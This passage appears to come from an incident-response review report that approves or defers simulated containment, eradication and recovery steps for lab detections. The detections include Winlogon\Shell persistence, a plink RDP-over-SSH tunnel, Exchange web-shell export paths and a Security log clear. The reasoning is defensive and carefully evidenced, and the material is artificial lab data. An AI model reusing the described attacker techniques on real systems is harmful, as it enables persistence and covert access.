| `NT-02:eradication:2-decode-the-burst-count-c` | T0 | done | Decoded: the 250 labels carry 3,000 bytes of hex, only 38% printable and not readable as text - consistent with encrypted, compressed or random filler. The labels do carry data. What the data is remains undetermined, so this supports 'possible DNS tunnelling test', not 'exfiltration'. |
| `NT-03:containment:1-block-egress-from-src-ip` | T1 | deferred | 24 connections from 192.168.1.199 to 46.101.251.172:80, 11 of them completed with bytes transferred, plus reused four-tuple groups - suggestive of polling, not proof of beaconing. With no process attribution and no reputation data, a block could just as easily break a legitimate updater. Deferred until the endpoint side is known. |
| `NT-03:eradication:2-attribute-the-connection` | T0 | deferred | There is no endpoint telemetry for 192.168.1.199 in the dataset, so this cannot be done from the repository. Deferred: it needs Sysmon Event 3, EDR or netstat-with-PID data from that host for the capture window. This is the item that decides NT-03. |
| `RT-01:containment:1-block-tool-path-executio` | T1 | approved | plink.exe run from IEUser's Desktop with -R remote forwarding, then 10.0.2.18:80 outbound and local connections to 127.0.0.2:3389 - an RDP-over-SSH tunnel pattern. Tunnel establishment is not proven, but staging plink from a desktop is not normal administration. Approved: application-control block for that path and the egress to 10.0.2.18:80. The 127.0.0.2:3389 entry is the local end of the tunnel, not a meaningful firewall target; leave local RDP alone. |
| `RT-01:eradication:2-remove-tool-path-from-ho` | T1 | approved | Approved, in order: hash and keep a copy of plink.exe, export any saved PuTTY/plink sessions and host keys from IEUser's registry hive (they show where the tunnel went), then remove the binary. Plink is a legitimate tool, so record that it was removed for its use here, not as malware. |
| `RT-02:containment:1-identify-the-session-tha` | T0 | deferred | Event 1102 (record 32950) attributes the Security log clear to EXAMPLE\Administrator, but the converted event has no LogonId, so the session - and whether it was approved maintenance - cannot be determined. The check ran without answering its own question, so I am moving it from done to deferred. It needs the original EVTX or a 4624 record for that logon. |
| `RT-02:containment:2-if-unapproved-reset-the-` | T1 | deferred | Conditional on the session check above, which is open. Deferred. A log clear followed by IPC$ access to winreg, lsarpc and srvsvc from 10.0.2.17 is a pattern worth chasing, but resetting the domain Administrator password without knowing who held the session has real operational cost. |
| `RT-02:recovery:3-forward-security-logs-fr` | T1 | approved | Whatever the 1102 turns out to be, the lesson stands: the only copy of the Security log lived on the host that cleared it. Forwarding WIN-77LTAPHIQ1R's Security log to the SIEM costs little and makes the next clear visible instead of destructive. Approved. |
| `RT-03:containment:1-restrict-winrm-on-host-t` | T1 | approved | winrshost.exe -> cmd.exe -> ipconfig.exe on DC1 as insecurebank\Administrator is remote discovery on a domain controller; it could be an admin, but WinRM on a DC should not be reachable from arbitrary hosts in any case. Restricting it to an approved admin-host list is standard hardening with predictable impact. Approved in simulation; confirm the admin jump hosts before applying for real. |
| `RT-03:recovery:2-identify-the-remote-clie` | T0 | deferred | Half answered: the account is insecurebank\Administrator (LogonId 0x12fe05, High integrity), but no 4624 for that LogonId is in the dataset, so the remote client address is unknown. I am recording this as deferred rather than done because the client is what decides whether this was authorised. It needs the DC Security log around record 17984. |
| `RT-04:containment:1-isolate-host-until-the-p` | T1 | approved | This is the strongest case in the set: a.exe from Downloads drops BRE6BgE2JubB.exe into a random AppData folder, sets Winlogon\Shell to launch it with explorer.exe, and userinit.exe then actually starts it. Persistence was not only configured but used. Approved: isolate IEWIN7 (simulated) until the registry value is restored and both binaries are collected. |
| `RT-04:eradication:2-restore-registry-key-to-` | T1 | approved | Approved, with sequencing: hash and collect BRE6BgE2JubB.exe before deleting it (the companion item only covers a.exe), then set Winlogon\Shell for SID ...-1000 back to explorer.exe alone. Also sweep the other Run and Winlogon keys - one persistence entry is rarely the only one. |
| `RT-04:eradication:3-collect-and-hash-dropper` | T1 | approved | Approved and should run first among the RT-04 eradication steps: collect and hash C:\Users\IEUser\Downloads\a.exe for analysis. No hash for the dropper exists in the evidence yet, so this is also what lets us hunt for it elsewhere. |
| `RT-04:recovery:4-verify-the-next-logon-on` | T0 | deferred | Can only be checked after eradication; the dataset ends before any clean logon. Deferred: after the registry restore, the next IEWIN7 logon should show userinit.exe -> explorer.exe with no BRE6BgE2JubB.exe child. |

## 5. Recommended next actions (from the deferred items)

- **SIEM-WEB-001** - Propose WAF rule review for /3.php, /1.php, /40.php (top paths) (NOT executed)
- **SIEM-WEB-001** - Resolve Week-2 gate 2: prove the row-level join between the firing trigger and the 112-request group from 255.102.154.224 before any source block.
- **SIEM-WEB-001** - Re-baseline the high-rate threshold (80 req/min) against normal traffic for /3.php and similar paths.
- **SIEM-MAL-003** - Propose isolation of host running C:\Users\WDAGUtilityAccount\AppData\Local\Temp\IXP001.TMP\2r8602.exe (NOT executed)
- **SIEM-MAL-003** - Remove C:\Users\WDAGUtilityAccount\AppData\Local\Temp\IXP001.TMP\2r8602.exe and its parent C:\Users\WDAGUtilityAccount\AppData\Local\Temp\IXP000.TMP\N1F90.exe from the affected host after evidence preservation.
- **SIEM-MAL-003** - Re-image the affected host if the hash verdict is malicious; monitor for connections to 104.80.2.104:443.
- **SIEM-WEB-004** - Re-test /index.php with the 3 recorded payloads after the fix; confirm the WAF rule review outcome.
- **SIEM-EXCH-005** - Check whether the export target files exist: \\win-dc-exch01.attackrange.local\C$\Program Files\Microsoft\Exchange Server\V15\FrontEnd\HttpProxy\owa\auth\ZnTQs2wv.aspx, \\win-dc-exch01.attackrange.local\C$\Program Files\Microsoft\Exchange Server\V15\FrontEnd\HttpProxy\owa\auth\43yYO1sP.aspx.
- **SIEM-EXCH-005** - Only after verification: remove the export requests and any created .aspx files on win-dc-exch01.attackrange.local (Week-3 lists automatic deletion as prohibited).
- **SIEM-EXCH-005** - Reset Administrator@attackrange.local credentials if misuse of the account is confirmed.
- **LT-02** - Match the 5 distinct sudo commands against change records; no action unless unauthorised.
- **LT-03** - Confirm whether the connection to 10.0.255.12:4444 succeeded (network_outcome is unknown in the evidence).
- **NT-01** - Confirm whether 192.168.16.132 is an authorised scanner (scan window, change record).
- **NT-01** - If unauthorised: block 192.168.16.132 from reaching 192.168.16.130 at the internal firewall.
- **NT-03** - Block egress from 192.168.1.199 to 46.101.251.172:80.
- **NT-03** - Attribute the 24 connections on 192.168.1.199 to a process (endpoint telemetry is not in the dataset).
- **RT-02** - Identify the session that cleared the Security log on WIN-77LTAPHIQ1R.example.corp and confirm whether Administrator activity was approved.
- **RT-02** - If unapproved: reset the Administrator password and restrict share access (winreg, lsarpc, srvsvc) from 10.0.2.17.
- **RT-03** - Identify the remote client and account behind winrshost.exe on DC1.insecurebank.local from authentication logs.
- **RT-04** - Verify the next logon on IEWIN7 starts only userinit.exe -> explorer.exe (no payload child process).

## 6. Safety position

- Real response execution: **disabled** - every approval above authorises a simulated action only.
- Tier-2 actions: **blocked** in the dispatcher, the CLI and the dashboard.
- Original evidence: **read-only**; no evidence file, Week-2 analysis or historical report was modified.
- No threat-intelligence verdict was fabricated; where a reputation lookup would be needed, the item is deferred.

